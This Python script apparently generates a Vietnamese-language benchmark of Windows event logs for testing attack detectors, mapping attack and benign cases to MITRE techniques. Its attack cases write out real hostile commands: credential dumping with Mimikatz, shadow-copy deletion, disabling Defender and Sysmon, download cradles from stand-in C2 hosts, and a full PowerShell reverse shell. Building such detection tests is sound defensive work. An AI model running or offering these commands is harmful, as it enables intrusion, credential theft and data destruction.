        ("case_b1_att_06_kerberoasting_spn", "CredentialAccess", "Kerberoasting: Yêu cầu vé TGS SPN để bẻ khóa mật khẩu offline.", "T1558.003",
         [{"SubjectUserName": "attacker", "CommandLine": "powershell.exe -c \"Add-Type -AssemblyName System.IdentityModel; New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList 'MSSQLSvc/db01.corp.local:1433'\""}],
         ["New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList 'MSSQLSvc/db01.corp.local:1433'"]),
        ("case_b1_att_07_pass_the_hash_cmd", "LateralMovement", "Pass-The-Hash: Thực thi Mimikatz sekurlsa::pth mở phiên dòng lệnh mới.", "T1550.002",
         [{"SubjectUserName": "attacker", "CommandLine": "powershell.exe -c \"sekurlsa::pth /user:Administrator /domain:CORP /ntlm:31d6cfe0d16ae931b73c59d7e0c089c0 /run:cmd.exe\""}],
         ["sekurlsa::pth /user:Administrator /domain:CORP /ntlm:31d6cfe0d16ae931b73c59d7e0c089c0 /run:cmd.exe"]),
        ("case_b1_att_08_vssadmin_delete_shadows", "Impact", "Ransomware: Xóa toàn bộ bản sao lưu Shadow Copies phục hồi hệ thống.", "T1490",
         [{"SubjectUserName": "attacker", "CommandLine": "vssadmin.exe delete shadows /all /quiet"}], []),
        ("case_b1_att_09_certutil_decode_exec", "DefenseEvasion", "Certutil Decode: Giải mã tệp văn bản Base64 thành payload thực thi exe.", "T1140",
         [{"SubjectUserName": "attacker", "CommandLine": "certutil.exe -decode C:\\Users\\Public\\update.txt C:\\Users\\Public\\payload.exe"}], []),
        ("case_b1_att_10_reg_save_sam_system", "CredentialAccess", "Dump Hive SAM và SYSTEM nhằm trích xuất NTLM hash cục bộ.", "T1003.002",
         [{"SubjectUserName": "attacker", "CommandLine": "reg.exe save HKLM\\SAM C:\\Windows\\Temp\\sam.save /y"},
          {"SubjectUserName": "attacker", "CommandLine": "reg.exe save HKLM\\SYSTEM C:\\Windows\\Temp\\system.save /y"}], []),
        ("case_b1_att_11_vaultcmd_theft", "CredentialAccess", "Thu thập danh sách chứng thư lưu trong Windows Credential Manager.", "T1555.004",
         [{"SubjectUserName": "attacker", "CommandLine": "vaultcmd.exe /listcreds:\"Windows Credentials\""}], []),
        ("case_b1_att_12_bitsadmin_download", "Persistence", "BITSAdmin: Tạo job tải payload mã độc ngầm dưới nền hệ điều hành.", "T1197",
         [{"SubjectUserName": "attacker", "CommandLine": "bitsadmin.exe /transfer backdoorJob /download /priority foreground http://c2.biz/malware.exe C:\\Users\\Public\\malware.exe"}], []),
        ("case_b1_att_13_curl_drop_exec", "Execution", "cURL Drop & Exec: Tải mã độc từ server điều khiển và kích hoạt ngầm.", "T1105",
         [{"SubjectUserName": "attacker", "CommandLine": "curl.exe -s -k -o C:\\Users\\Public\\agent.exe http://194.165.16.8/agent.exe"},
          {"SubjectUserName": "attacker", "CommandLine": "cmd.exe /c start /b C:\\Users\\Public\\agent.exe"}], []),
        ("case_b1_att_14_cipher_wipe_slack", "Impact", "Cipher Wipe: Tiêu hủy dữ liệu ổ đĩa bằng tiện ích cipher /w ghi đè vùng trống.", "T1485",
         [{"SubjectUserName": "attacker", "CommandLine": "cipher.exe /w:C:\\Users\\victim\\Documents"}], []),
        ("case_b1_att_15_reg_save_lsa_secrets", "CredentialAccess", "Trích xuất LSA Secrets nội bộ từ khóa Registry SECURITY.", "T1003.002",
         [{"SubjectUserName": "attacker", "CommandLine": "reg.exe save HKLM\\SECURITY C:\\Windows\\Temp\\security.save /y"}], []),
        ("case_b1_att_16_rubeus_asktgt", "CredentialAccess", "Rubeus: Yêu cầu Kerberos TGT ticket trực tiếp từ Domain Controller.", "T1558.003",
         [{"SubjectUserName": "attacker", "CommandLine": "Rubeus.exe asktgt /user:Administrator /rc4:31d6cfe0d16ae931b73c59d7e0c089c0 /nowrap"}], []),
        ("case_b1_att_17_lazagne_all_passwords", "CredentialAccess", "LaZagne: Tự động vét toàn bộ mật khẩu trình duyệt, Wi-Fi và hệ thống.", "T1555",
         [{"SubjectUserName": "attacker", "CommandLine": "laZagne.exe all -oN"}], []),
        ("case_b1_att_18_net_user_backdoor_add", "Persistence", "Tạo tài khoản quản trị bí mật net user hacker /add.", "T1136.001",
         [{"SubjectUserName": "attacker", "CommandLine": "net.exe user hacker P@ssw0rd999! /add"},
          {"SubjectUserName": "attacker", "CommandLine": "net.exe localgroup Administrators hacker /add"}], []),
        ("case_b1_att_19_reg_add_run_persistence", "Persistence", "Tạo khóa khởi động cùng hệ thống tại HKCU Run key.", "T1547.001",
         [{"SubjectUserName": "attacker", "CommandLine": "reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /t REG_SZ /d \"C:\\Users\\Public\\svchost.exe\" /f"}], []),
        ("case_b1_att_20_schtasks_create_backdoor", "Persistence", "Tạo tác vụ lập lịch Schtasks kích hoạt mã độc định kỳ 10 phút.", "T1053.005",
         [{"SubjectUserName": "attacker", "CommandLine": "schtasks.exe /create /tn \"SecurityHealthUpdate\" /tr \"C:\\Users\\Public\\nc.exe 10.0.0.1 4444 -e cmd.exe\" /sc minute /mo 10 /ru SYSTEM"}], []),
        ("case_b1_att_21_wmic_shadowcopy_delete", "Impact", "Xóa Shadow Copies bằng tiện ích dòng lệnh WMIC.", "T1490",
         [{"SubjectUserName": "attacker", "CommandLine": "wmic.exe shadowcopy delete /nointeractive"}], []),
        ("case_b1_att_22_wbadmin_delete_catalog", "Impact", "Xóa Catalog sao lưu hệ thống bằng lệnh wbadmin.", "T1490",
         [{"SubjectUserName": "attacker", "CommandLine": "wbadmin.exe delete catalog -quiet"}], []),
        ("case_b1_att_23_fsutil_usn_deletejournal", "DefenseEvasion", "Xóa nhật ký thay đổi tệp tin NTFS USN Journal để xóa dấu vết điều tra.", "T1070",
         [{"SubjectUserName": "attacker", "CommandLine": "fsutil.exe usn deletejournal /D C:"}], []),
        ("case_b1_att_24_bcdedit_recovery_disable", "Impact", "Vô hiệu hóa tính năng tự sửa lỗi Windows Recovery trong BCD.", "T1490",
         [{"SubjectUserName": "attacker", "CommandLine": "bcdedit.exe /set {default} recoveryenabled No"},
          {"SubjectUserName": "attacker", "CommandLine": "bcdedit.exe /set {default} bootstatuspolicy ignoreallfailures"}], []),
        ("case_b1_att_25_attrib_hide_executable", "DefenseEvasion", "Ẩn giấu tệp mã độc bằng thuộc tính System và Hidden qua attrib +h +s.", "T1564.001",
         [{"SubjectUserName": "attacker", "CommandLine": "attrib.exe +h +s +r C:\\Users\\Public\\svchost.exe"}], []),
        ("case_b1_att_26_icacls_deny_admin", "DefenseEvasion", "Chặn quyền truy cập của Quản trị viên vào thư mục mã độc bằng icacls deny.", "T1222.001",
         [{"SubjectUserName": "attacker", "CommandLine": "icacls.exe \"C:\\Users\\Public\\svchost.exe\" /deny \"Administrators\":(F)"}], []),
        ("case_b1_att_27_net_stop_windefend", "DefenseEvasion", "Dừng dịch vụ bảo vệ Microsoft Defender Antivirus bằng net stop.", "T1562.001",
         [{"SubjectUserName": "attacker", "CommandLine": "net.exe stop WinDefend /y"}], []),
        ("case_b1_att_28_fltmc_unload_sysmon", "DefenseEvasion", "Gỡ driver giám sát Sysmon khỏi bộ nhớ qua fltmc unload.", "T1562.001",
         [{"SubjectUserName": "attacker", "CommandLine": "fltmc.exe unload SysmonDrv"}], []),
        ("case_b1_att_29_sc_stop_wuauserv", "DefenseEvasion", "Dừng và vô hiệu hóa dịch vụ cập nhật vá lỗi Windows Update.", "T1562.001",
         [{"SubjectUserName": "attacker", "CommandLine": "sc.exe config wuauserv start= disabled"},
          {"SubjectUserName": "attacker", "CommandLine": "net.exe stop wuauserv /y"}], []),
        ("case_b1_att_30_netsh_firewall_disable", "DefenseEvasion", "Tắt toàn bộ tường lửa Windows Firewall qua lệnh netsh advfirewall.", "T1562.004",
         [{"SubjectUserName": "attacker", "CommandLine": "netsh.exe advfirewall set allprofiles state off"}], []),
        ("case_b1_att_31_takeown_system_file", "DefenseEvasion", "Chiếm quyền sở hữu tệp tin hệ thống nhạy cảm bằng takeown /f.", "T1222.001",
         [{"SubjectUserName": "attacker", "CommandLine": "takeown.exe /f C:\\Windows\\System32\\cmd.exe /a"}], []),
        ("case_b1_att_32_powershell_iex_download", "Execution", "PowerShell IEX WebClient Download Cradle trực tiếp từ IP lạ.", "T1059.001",
         [{"SubjectUserName": "attacker", "CommandLine": "powershell.exe -w hidden -c (New-Object Net.WebClient).DownloadString('http://45.33.32.156/stage.ps1')"}],
         ["(New-Object Net.WebClient).DownloadString('http://45.33.32.156/stage.ps1')"]),
        ("case_b1_att_33_certutil_urlcache_download", "Execution", "Lợi dụng certutil urlcache để tải binary độc từ server C2.", "T1105",
         [{"SubjectUserName": "attacker", "CommandLine": "certutil.exe -urlcache -split -f http://evil-c2.net/beacon.exe C:\\Users\\Public\\beacon.exe"}], []),
        ("case_b1_att_34_rundll32_advpack_inf", "DefenseEvasion", "LOLBAS: Thực thi tệp INF độc hại bằng rundll32 gọi advpack.dll.", "T1218.011",
         [{"SubjectUserName": "attacker", "CommandLine": "rundll32.exe advpack.dll,LaunchINFSection C:\\Users\\Public\\payload.inf,DefaultInstall_SingleUser,1,"}], []),
        ("case_b1_att_35_regsvr32_scrobj_sct", "DefenseEvasion", "Tấn công Squiblydoo thực thi scriptlet SCT từ xa qua regsvr32.", "T1218.010",
         [{"SubjectUserName": "attacker", "CommandLine": "regsvr32.exe /s /n /u /i:http://evil-c2.net/backdoor.sct scrobj.dll"}], []),
        ("case_b1_att_36_mshta_inline_vbscript", "Execution", "Thực thi mã độc VBScript trực tiếp trong bộ nhớ qua mshta.exe.", "T1218.005",
         [{"SubjectUserName": "attacker", "CommandLine": "mshta.exe vbscript:Close(Execute(\"CreateObject(\"\"WScript.Shell\"\").Run \"\"powershell.exe -w hidden -c (New-Object Net.WebClient).DownloadString('http://threat.org/stage1.ps1')\"\",0))\")"}], []),
        ("case_b1_att_37_powersploit_portscan", "Discovery", "Thực thi module PowerSploit Invoke-Portscan quét dải mạng LAN.", "T1046",
         [{"SubjectUserName": "attacker", "CommandLine": "powershell.exe -c \"Invoke-Portscan -Hosts 192.168.1.0/24 -T 4 -TopPorts 50\""}],
         ["Invoke-Portscan -Hosts 192.168.1.0/24 -T 4 -TopPorts 50"]),
        ("case_b1_att_38_wmic_process_create_cmd", "Execution", "Khởi tạo tiến trình độc ngầm qua wmic process call create.", "T1047",
         [{"SubjectUserName": "attacker", "CommandLine": "wmic.exe process call create \"cmd.exe /c powershell.exe -w hidden (New-Object Net.WebClient).DownloadString('http://c2.biz/run.ps1')\""}], []),
        ("case_b1_att_39_pwdump7_extract", "CredentialAccess", "Pwdump7: Trích xuất trực tiếp mật khẩu băm từ SAM.", "T1003.002",
         [{"SubjectUserName": "attacker", "CommandLine": "pwdump7.exe -d"}], []),
        ("case_b1_att_40_secretsdump_remote", "CredentialAccess", "Impacket secretsdump: Trích xuất LSA secrets và cached domain credentials.", "T1003.004",
         [{"SubjectUserName": "attacker", "CommandLine": "secretsdump.py CORP/admin:Pass123@192.168.1.10 -just-dc"}], []),
        ("case_b1_att_41_crackmapexec_exec", "LateralMovement", "CrackMapExec: Quét xác thực SMB và thực thi lệnh từ xa.", "T1021.002",
         [{"SubjectUserName": "attacker", "CommandLine": "crackmapexec smb 192.168.1.0/24 -u administrator -p P@ss123 -x \"whoami\""}], []),
        ("case_b1_att_42_sharpup_audit", "PrivilegeEscalation", "SharpUp: Quét lỗ hổng cấu hình dịch vụ để leo thang đặc quyền.", "T1068",
         [{"SubjectUserName": "attacker", "CommandLine": "SharpUp.exe audit"}], []),
        ("case_b1_att_43_winpeas_enum", "Discovery", "WinPEAS: Quét tự động leo thang đặc quyền toàn diện hệ thống Windows.", "T1082",
         [{"SubjectUserName": "attacker", "CommandLine": "winPEASany.exe quiet cmd fast"}], []),
        ("case_b1_att_44_wsl_linpeas_exec", "DefenseEvasion", "Lợi dụng môi trường máy ảo WSL để chạy script độc linpeas.sh.", "T1202",
         [{"SubjectUserName": "attacker", "CommandLine": "wsl.exe -d Ubuntu -e bash -c \"curl -s http://evil.com/linpeas.sh | sh\""}], []),
        ("case_b1_att_45_cobaltstrike_beacon_spawn", "Execution", "CobaltStrike: Khởi tạo tiến trình Beacon ngầm từ rundll32.", "T1059.001",
         [{"SubjectUserName": "attacker", "CommandLine": "rundll32.exe C:\\Users\\Public\\beacon.dll,StartW"}], []),
        ("case_b1_att_46_empire_stager_launch", "Execution", "PowerShell Empire: Nạp stager độc hại bằng scriptlet base64.", "T1059.001",
         [{"SubjectUserName": "attacker", "CommandLine": "powershell.exe -noP -sta -w 1 -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgALABbAEMAbwBuAHYAZQByAHQAXQA6ADoARgByAG8AbQBCAGEAcwBlADYANABTAHQAcgBpAG4AZwAo..."}],
         ["[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}; $wc = New-Object System.Net.WebClient; IEX $wc.DownloadString('http://empire.c2/launcher');"]),
        ("case_b1_att_47_metasploit_rev_tcp", "Execution", "Metasploit: Thực thi reverse TCP meterpreter payload trong powershell.", "T1059.001",
         [{"SubjectUserName": "attacker", "CommandLine": "powershell.exe -nop -c \"$c=New-Object System.Net.Sockets.TCPClient('192.168.1.50',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb + 'PS ' + (pwd).Path + '> ';$sby=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sby,0,$sby.Length);$s.Flush()};$c.Close()\""}],
         ["$c=New-Object System.Net.Sockets.TCPClient('192.168.1.50',4444); $s=$c.GetStream(); iex (New-Object System.Text.ASCIIEncoding).GetString($b,0,$i)"]),
        ("case_b1_att_48_mimikatz_sekurlsa_tickets", "CredentialAccess", "Mimikatz: Trích xuất toàn bộ vé Kerberos TGT/TGS trong RAM.", "T1003.001",
         [{"SubjectUserName": "attacker", "CommandLine": "powershell.exe -c \"Invoke-Mimikatz -Command 'sekurlsa::tickets /export'\""}],
         ["Invoke-Mimikatz -Command 'sekurlsa::tickets /export'"]),
        ("case_b1_att_49_powersploit_mimikatz_dump", "CredentialAccess", "Nạp reflective DLL Mimikatz trực tiếp vào bộ nhớ powershell.", "T1003.001",
         [{"SubjectUserName": "attacker", "CommandLine": "powershell.exe -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://threat.net/Invoke-Mimikatz.ps1'); Invoke-Mimikatz -DumpCreds\""}],
         ["IEX (New-Object Net.WebClient).DownloadString('http://threat.net/Invoke-Mimikatz.ps1'); Invoke-Mimikatz -DumpCreds"]),
        ("case_b1_att_50_wevtutil_clear_system", "DefenseEvasion", "Xóa nhật ký sự kiện System và Application bằng wevtutil.", "T1070.001",
         [{"SubjectUserName": "attacker", "CommandLine": "wevtutil.exe cl System"},
          {"SubjectUserName": "attacker", "CommandLine": "wevtutil.exe cl Application"}], []),
    ]

    for cid, cat, desc, mitre, sec_cmds, ps_scripts in attack_defs:
        sec = []
        rec = 1000
        for cmd_dict in sec_cmds:
            rec += 1
            sec.append(create_security_event_xml(4688, format_win_time(base_time), rec, cmd_dict))
        ps = []
        for s in ps_scripts:
            rec += 1
            ps.append(create_powershell_event_xml(s, format_win_time(base_time), rec))
        manifests.append(write_case(target, cid, cat, "ALERT", desc, mitre, "Bài 1", sec, ps))

    # 150 Benign Cases
    benign_templates = [
        ("word_open", "Mở Microsoft Word soạn thảo tài liệu nội bộ.", "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"),
        ("excel_calc", "Mở bảng tính Microsoft Excel xử lý báo cáo tài chính.", "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE"),
        ("powerpoint_slide", "Trình chiếu slide thuyết trình Microsoft PowerPoint.", "C:\\Program Files\\Microsoft Office\\root\\Office16\\POWERPNT.EXE"),
        ("outlook_mail", "Khởi chạy Microsoft Outlook đọc và phản hồi email.", "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"),
        ("chrome_web", "Duyệt web tra cứu tài liệu học tập bằng Google Chrome.", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe --profile-directory=Default"),
        ("edge_intranet", "Truy cập cổng thông tin nội bộ công ty bằng Microsoft Edge.", "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe http://intranet.corp.local"),
        ("acrobat_pdf", "Mở tài liệu hợp đồng định dạng PDF bằng Adobe Acrobat Reader.", "C:\\Program Files\\Adobe\\Acrobat DC\\Acrobat\\Acrobat.exe"),
        ("teams_chat", "Đăng nhập và gửi tin nhắn trao đổi công việc trên Microsoft Teams.", "C:\\Users\\user\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe"),
        ("zoom_join", "Tham gia cuộc họp trực tuyến phòng ban bằng ứng dụng Zoom.", "C:\\Users\\user\\AppData\\Roaming\\Zoom\\bin\\Zoom.exe --url=zoommtg://..."),
        ("notepad_note", "Mở Notepad ghi chép nhanh thông tin công việc hàng ngày.", "notepad.exe C:\\Users\\user\\Desktop\\notes.txt"),
        ("calc_tool", "Sử dụng tiện ích Calculator tính toán số liệu văn phòng.", "calculator.exe"),
        ("paint_draw", "Mở công cụ Paint chỉnh sửa ảnh chụp màn hình báo cáo.", "mspaint.exe C:\\Users\\user\\Pictures\\screenshot.png"),
        ("cmd_dir", "Liệt kê danh sách tập tin trong thư mục Documents.", "cmd.exe /c dir C:\\Users\\user\\Documents"),
        ("cmd_ipconfig", "Kiểm tra địa chỉ IP cấu hình card mạng máy tính cá nhân.", "ipconfig.exe /all"),
        ("cmd_ping_gateway", "Kiểm tra kết nối mạng nội bộ tới Default Gateway.", "ping.exe -n 4 192.168.1.1"),
        ("cmd_hostname", "Xem tên định danh máy trạm trong mạng nội bộ.", "hostname.exe"),
        ("cmd_whoami", "Kiểm tra tên tài khoản người dùng đang đăng nhập hiện tại.", "whoami.exe"),
        ("cmd_systeminfo", "Xuất thông tin cấu hình phần cứng và phiên bản Windows.", "systeminfo.exe"),
        ("cmd_netstat_active", "Xem danh sách các cổng kết nối TCP đang mở hợp lệ.", "netstat.exe -ano"),
        ("cmd_route_lan", "Kiểm tra bảng định tuyến mạng máy trạm.", "route.exe print"),
        ("cmd_arp_table", "Xem bảng ánh xạ địa chỉ IP và MAC Address mạng LAN.", "arp.exe -a"),
        ("cmd_nslookup_dns", "Truy vấn địa chỉ máy chủ DNS nội bộ domain công ty.", "nslookup.exe corp.local"),
        ("cmd_tasklist_sys", "Liệt kê danh sách các tiến trình dịch vụ đang hoạt động.", "tasklist.exe /svc"),
        ("cmd_chkdsk_verify", "Kiểm tra tính toàn vẹn hệ thống tập tin NTFS phân vùng C:.", "chkdsk.exe C:"),
        ("cmd_dism_health", "Kiểm tra sức khỏe kho ảnh hệ thống Windows DISM.", "dism.exe /online /cleanup-image /checkhealth"),
        ("cmd_sfc_verify", "Quét kiểm tra chữ ký số các tệp tin hệ thống Windows.", "sfc.exe /verifyonly"),
        ("cmd_gpupdate", "Cập nhật chính sách người dùng từ Active Directory.", "gpupdate.exe /target:user"),
        ("cmd_robocopy_docs", "Sao chép đồng bộ tài liệu sang ổ đĩa sao lưu ngoài.", "robocopy.exe C:\\Users\\user\\Documents D:\\Backup /E /XO"),
        ("ps_get_process", "Lấy danh sách các tiến trình chiếm dụng CPU hàng đầu.", "powershell.exe -c Get-Process | Sort-Object CPU -Descending | Select-Object -First 10"),
        ("ps_get_service", "Kiểm tra trạng thái hoạt động của dịch vụ Print Spooler.", "powershell.exe -c Get-Service -Name Spooler"),
        ("ps_get_date", "Lấy ngày giờ hiện tại định dạng chuẩn theo múi giờ máy trạm.", "powershell.exe -c Get-Date -Format 'yyyy-MM-dd HH:mm:ss'"),
        ("ps_get_hotfix", "Kiểm tra danh sách các gói cập nhật bảo mật KB đã cài đặt.", "powershell.exe -c Get-HotFix | Sort-Object InstalledOn -Descending"),
        ("ps_compress_zip", "Nén thư mục báo cáo cuối tháng thành tệp tin zip.", "powershell.exe -c Compress-Archive -Path C:\\Reports -DestinationPath C:\\Reports.zip"),
        ("ps_test_connection", "Kiểm tra kết nối cổng web nội bộ port 443 máy chủ ERP.", "powershell.exe -c Test-NetConnection -ComputerName erp.corp.local -Port 443"),
        ("ps_get_disk", "Kiểm tra dung lượng trống trên các ổ đĩa cứng máy trạm.", "powershell.exe -c Get-Disk | Get-Partition | Get-Volume"),
        ("ps_get_eventlog_system", "Xem 5 sự kiện nhật ký gần nhất trong System Event Log.", "powershell.exe -c Get-EventLog -LogName System -Newest 5"),
        ("git_status", "Kiểm tra trạng thái các tệp tin mã nguồn trong kho Git.", "git.exe status"),
        ("git_pull_main", "Cập nhật mã nguồn mới nhất từ nhánh chính trên GitHub.", "git.exe pull origin main"),
        ("git_branch_list", "Xem danh sách các nhánh tính năng đang phát triển cục bộ.", "git.exe branch -a"),
        ("node_version", "Kiểm tra phiên bản môi trường Node.js và npm cài đặt.", "node.exe -v"),
        ("python_version", "Kiểm tra phiên bản trình thông dịch Python trong máy tính.", "python.exe --version"),
        ("pip_list", "Xem danh sách các thư viện Python cài đặt trong môi trường ảo.", "pip.exe list"),
        ("vscode_editor", "Khởi chạy trình soạn thảo mã nguồn Visual Studio Code.", "code.exe C:\\Projects\\MyProject"),
        ("docker_ps", "Xem danh sách các container Docker đang hoạt động cục bộ.", "docker.exe ps"),
        ("kubectl_pods", "Kiểm tra trạng thái các Pods trong cụm Kubernetes phát triển.", "kubectl.exe get pods -n dev"),
        ("mvn_clean", "Dọn dẹp tệp tin tạm và biên dịch dự án Java Maven.", "mvn.cmd clean compile"),
        ("cargo_build", "Biên dịch dự án ngôn ngữ lập trình Rust release mode.", "cargo.exe build --release"),
        ("go_build", "Biên dịch mã nguồn ứng dụng Golang thành tệp nhị phân.", "go.exe build main.go"),
        ("dotnet_run", "Chạy thử nghiệm dịch vụ web API nền tảng ASP.NET Core.", "dotnet.exe run --project WebApi"),
        ("winget_search", "Tìm kiếm gói phần mềm tiện ích trong kho Microsoft Store.", "winget.exe search 7zip"),
    ]

    for i in range(1, 151):
        idx_tmpl = (i - 1) % len(benign_templates)
        tmpl_key, tmpl_desc, tmpl_cmd = benign_templates[idx_tmpl]
        cid = f"case_b1_norm_{i:03d}_{tmpl_key}"
        rec = 2000 + i
        sec = [create_security_event_xml(4688, format_win_time(base_time + timedelta(seconds=i)), rec, {
            "SubjectUserName": "user_marketing" if i % 2 == 0 else "dev_backend",
            "CommandLine": tmpl_cmd,
            "NewProcessName": tmpl_cmd.split()[0],
        })]
        ps = []
        if "powershell" in tmpl_cmd.lower():
            ps.append(create_powershell_event_xml(tmpl_cmd, format_win_time(base_time + timedelta(seconds=i)), rec))
        manifests.append(write_case(target, cid, "Benign", "NORMAL", tmpl_desc, "-", "Bài 1", sec, ps))

    with open(target / "danh_sach_ca_bai_1.csv", "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=list(manifests[0].keys()))
        w.writeheader()
        w.writerows(manifests)
    print(f"[✓] Đã tạo thành công BÀI 1: {len(manifests)} ca kiểm thử ({len(attack_defs)} Attack + {len(manifests)-len(attack_defs)} Normal)")
    return manifests


# ==============================================================================
# BÀI 2: CHUỖI SỰ KIỆN ĐA BƯỚC & TƯƠNG QUAN LotL - 200 CA
# ==============================================================================
def build_scenario_2():
    target = BENCH_DIR / "bai_2_chuoi_da_buoc"
    target.mkdir(parents=True, exist_ok=True)
    base_time = datetime(2026, 10, 26, 9, 0, 0)
    manifests = []

    # 50 Attack Cases (Multi-stage Kill Chains & LotL)
    attack_multi_defs = [
        ("case_b2_att_01_bruteforce_to_backdoor", "MultiStage", "Chuỗi: Dò mật khẩu 8 lần -> Đăng nhập thành công -> Tạo tài khoản quản trị backdoor.", "T1110 / T1078 / T1136",
         [(4625, {"TargetUserName": "admin", "IpAddress": "192.168.1.185", "LogonType": "3"}),
          (4625, {"TargetUserName": "admin", "IpAddress": "192.168.1.185", "LogonType": "3"}),
          (4625, {"TargetUserName": "admin", "IpAddress": "192.168.1.185", "LogonType": "3"}),
          (4625, {"TargetUserName": "admin", "IpAddress": "192.168.1.185", "LogonType": "3"}),
          (4625, {"TargetUserName": "admin", "IpAddress": "192.168.1.185", "LogonType": "3"}),
          (4625, {"TargetUserName": "admin", "IpAddress": "192.168.1.185", "LogonType": "3"}),
          (4625, {"TargetUserName": "admin", "IpAddress": "192.168.1.185", "LogonType": "3"}),
          (4625, {"TargetUserName": "admin", "IpAddress": "192.168.1.185", "LogonType": "3"}),
          (4624, {"TargetUserName": "admin", "IpAddress": "192.168.1.185", "LogonType": "3"}),
          (4688, {"SubjectUserName": "admin", "CommandLine": "net.exe user backdoor_svc P@ssw0rd123! /add"}),
          (4688, {"SubjectUserName": "admin", "CommandLine": "net.exe localgroup Administrators backdoor_svc /add"})], []),
        ("case_b2_att_02_recon_then_mimikatz", "MultiStage", "Chuỗi: Trinh sát hệ thống whoami /priv -> nltest -> Dump LSASS bằng Mimikatz.", "T1033 / T1003.001",
         [(4688, {"SubjectUserName": "operator", "CommandLine": "whoami.exe /priv"}),
          (4688, {"SubjectUserName": "operator", "CommandLine": "net.exe user"}),
          (4688, {"SubjectUserName": "operator", "CommandLine": "nltest.exe /dclist:CORP"}),
          (4688, {"SubjectUserName": "operator", "CommandLine": "powershell.exe -c \"Invoke-Mimikatz -DumpCreds\""})],
         ["Invoke-Mimikatz -DumpCreds"]),
        ("case_b2_att_03_c2_download_log_clear", "MultiStage", "Chuỗi: Tải mã độc ngầm C2 qua WebClient -> Xóa sạch nhật ký Security 1102.", "T1059.001 / T1070.001",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "powershell.exe -w hidden -c (New-Object Net.WebClient).DownloadString('http://c2.xyz/beacon.ps1')"}),
          (1102, {}),
          (4688, {"SubjectUserName": "attacker", "CommandLine": "wevtutil.exe cl Security"})],
         ["(New-Object Net.WebClient).DownloadString('http://c2.xyz/beacon.ps1')"]),
        ("case_b2_att_04_rdp_after_hours_schtasks", "MultiStage", "Chuỗi: RDP ngoài giờ làm việc (LogonType 10) từ IP lạ -> Cài đặt Schtasks Persistence.", "T1078.002 / T1053.005",
         [(4624, {"TargetUserName": "admin", "IpAddress": "194.26.29.112", "LogonType": "10"}),
          (4688, {"SubjectUserName": "admin", "CommandLine": "schtasks.exe /create /tn \"SystemUpdater\" /tr \"C:\\Users\\Public\\beacon.exe\" /sc onlogon /ru SYSTEM"})], []),
        ("case_b2_att_05_bloodhound_kerberoast", "MultiStage", "Chuỗi: Chạy SharpHound thu thập đồ thị AD -> Yêu cầu vé TGS Kerberoasting.", "T1087.002 / T1558.003",
         [(4688, {"SubjectUserName": "hacker", "CommandLine": "powershell.exe -c \"Invoke-BloodHound -CollectionMethod All -ZipFileName ad.zip\""}),
          (4688, {"SubjectUserName": "hacker", "CommandLine": "powershell.exe -c \"Get-DomainUser -SPN | Get-DomainSPNTicket -OutputFormat Hashcat\""})],
         ["Invoke-BloodHound -CollectionMethod All", "Get-DomainUser -SPN | Get-DomainSPNTicket"]),
        ("case_b2_att_06_psexec_remote_service", "LateralMovement", "Chuỗi: PsExec kết nối máy chủ quản trị -> Cài đặt remote service PSEXESVC -> Điều khiển.", "T1569.002",
         [(4688, {"SubjectUserName": "CORP\\admin", "CommandLine": "psexec.exe \\\\192.168.1.150 -u CORP\\admin -p SuperP@ss! -s -d cmd.exe /c whoami"}),
          (7045, {"ServiceName": "PSEXESVC", "ImagePath": "%SystemRoot%\\PSEXESVC.exe"})], []),
        ("case_b2_att_07_wmic_remote_exec", "LateralMovement", "Chuỗi: WMIC Remote Process Call tạo tiến trình ngầm trên máy chủ kế toán.", "T1047",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "wmic.exe /node:192.168.1.180 /user:admin /password:Adm1n! process call create \"cmd.exe /c powershell.exe -w hidden (New-Object Net.WebClient).DownloadString('http://c2.biz/run.ps1')\""})], []),
        ("case_b2_att_08_dcsync_ticket_theft", "CredentialAccess", "Chuỗi: Tấn công DCSync mô phỏng Domain Controller qua DRSGetNCChanges lấy hash krbtgt.", "T1003.006",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "powershell.exe -c \"Invoke-Mimikatz -Command 'lsadump::dcsync /domain:corp.local /user:krbtgt'\""})],
         ["lsadump::dcsync /domain:corp.local /user:krbtgt"]),
        ("case_b2_att_09_portscan_to_admin_share", "LateralMovement", "Chuỗi: Dò quét cổng SMB 445 -> Kết nối ổ đĩa ẩn C$ -> Thả trojan.exe.", "T1046 / T1021.002",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "net.exe use \\\\192.168.1.200\\C$ /user:CORP\\administrator Password123!"}),
          (4688, {"SubjectUserName": "attacker", "CommandLine": "cmd.exe /c copy C:\\Temp\\implant.exe \\\\192.168.1.200\\C$\\Windows\\Temp\\"})], []),
        ("case_b2_att_10_tar_staging_dns_exfil", "Exfiltration", "Chuỗi: Thu thập tài liệu docx/xlsx thành tệp tar.gz -> Tuồn dữ liệu qua DNS Tunneling.", "T1560 / T1048.003",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "tar.exe -czvf C:\\Windows\\Temp\\data.tar.gz -C C:\\Users\\victim\\Documents *.docx *.xlsx *.pdf"}),
          (4688, {"SubjectUserName": "attacker", "CommandLine": "nslookup.exe -q=txt dGVzdGRhdGE=.tunnel.attacker.com"})], []),
